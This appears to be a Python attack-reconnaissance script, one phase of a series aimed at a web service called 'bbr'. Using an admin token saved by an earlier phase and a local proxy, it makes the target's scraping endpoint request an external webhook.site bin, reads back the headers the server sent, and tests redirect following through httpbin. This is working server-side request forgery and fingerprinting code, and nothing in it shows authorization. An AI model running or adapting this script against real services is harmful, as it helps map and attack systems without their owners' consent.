#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Phase34a (Task A) - black-box Node runtime / HTTP client fingerprint for bbr.

Read-only probes via Clash http://127.0.0.1:7897, single-threaded, >=1.6s spacing:
  1. GET  /api/auth/me                                  (token validity baseline)
  2. create a fresh webhook.site request bin (external, not target)
  3. POST /api/caiji/xianyu {"url": <webhook bin>}      (target fetches it; we read the captured request)
  4. GET  webhook.site/token/<uuid>/requests            (external; read headers the target sent)
  5. POST /api/caiji/xianyu {"url": httpbin redirect-to} (does the client follow redirects / what is finalUrl)
  6. GET  /api/health                                   (runtime-leak check)
No malicious Brotli, no writes, no auth changes.
"""
import json, os, sys, time, urllib.request, urllib.error, ssl

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.abspath(os.path.join(HERE, ".."))
sys.path.insert(0, os.path.join(ROOT, "phase4"))
import bbr_client as bc

PROXY = "http://127.0.0.1:7897"
EV = os.path.join(HERE, "evidence")
os.makedirs(EV, exist_ok=True)
OUT = os.path.join(EV, "p34a_fingerprint_%s.json" % time.strftime("%Y%m%d_%H%M%S"))
admin = open(os.path.join(ROOT, "phase15", "admin_token.txt"), encoding="utf-8").read().strip()

log = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "proxy": PROXY, "steps": []}
def save():
    json.dump(log, open(OUT, "w", encoding="utf-8"), ensure_ascii=False, indent=1)

def ext_get(url, timeout=30):
    ctx = ssl.create_default_context()
    op = urllib.request.build_opener(urllib.request.ProxyHandler({"https": PROXY, "http": PROXY}),
                                     urllib.request.HTTPSHandler(context=ctx))
    req = urllib.request.Request(url, headers={"User-Agent": bc.UA, "Accept": "application/json"})
    with op.open(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", "replace")

def ext_post(url, data=b"{}", timeout=30):
    ctx = ssl.create_default_context()
    op = urllib.request.build_opener(urllib.request.ProxyHandler({"https": PROXY, "http": PROXY}),
                                     urllib.request.HTTPSHandler(context=ctx))
    req = urllib.request.Request(url, data=data, method="POST",
                                 headers={"User-Agent": bc.UA, "Content-Type": "application/json", "Accept": "application/json"})
    with op.open(req, timeout=timeout) as r:
        return r.status, r.read().decode("utf-8", "replace")

def target(name, method, path, body=None, show=600):
    r = bc.send(method, path, token=admin, json_body=body, proxy=PROXY, timeout=45)
    raw = r.get("body") or b""
    try:
        j = json.loads(raw.decode("utf-8", "replace"))
    except Exception:
        j = raw[:show].decode("utf-8", "replace")
    rec = {"name": name, "method": method, "path": path, "body": body, "status": r.get("status"), "ms": r.get("ms"), "resp": j}
    log["steps"].append(rec)
    print(name, "->", r.get("status"), r.get("ms"), "ms |", json.dumps(j, ensure_ascii=False)[:show], flush=True)
    save()
    time.sleep(1.6)
    return j

# 1) baseline: token still valid
target("auth_me", "GET", "/api/auth/me")

# 2) fresh request bin
st, txt = ext_post("https://webhook.site/token")
tok = json.loads(txt)
uuid = tok["uuid"]
log["webhook_bin"] = {"uuid": uuid, "url": "https://webhook.site/" + uuid, "create_status": st}
print("webhook bin:", uuid, flush=True)
save()

# 3) target fetches the bin
target("caiji_webhook_bin", "POST", "/api/caiji/xianyu", {"url": "https://webhook.site/" + uuid})

# 4) read what the target sent
st, txt = ext_get("https://webhook.site/token/%s/requests?sort=created_at" % uuid)
try:
    cap = json.loads(txt)
except Exception:
    cap = {"_raw": txt[:2000]}
log["webhook_capture"] = {"status": st, "data": cap}
print("captured requests:", len(cap.get("data", [])), flush=True)
for req in cap.get("data", []):
    print("  method", req.get("method"), "url", req.get("url"), "ip", req.get("ip"))
    print("  headers:", json.dumps(req.get("headers"), ensure_ascii=False)[:900])
save()

# 5) redirect behaviour + finalUrl
target("caiji_redirect_to_json", "POST", "/api/caiji/xianyu",
       {"url": "https://httpbin.org/redirect-to?url=https%3A%2F%2Fhttpbin.org%2Fjson"})

# 6) health endpoint
target("health", "GET", "/api/health")

print("saved", OUT)
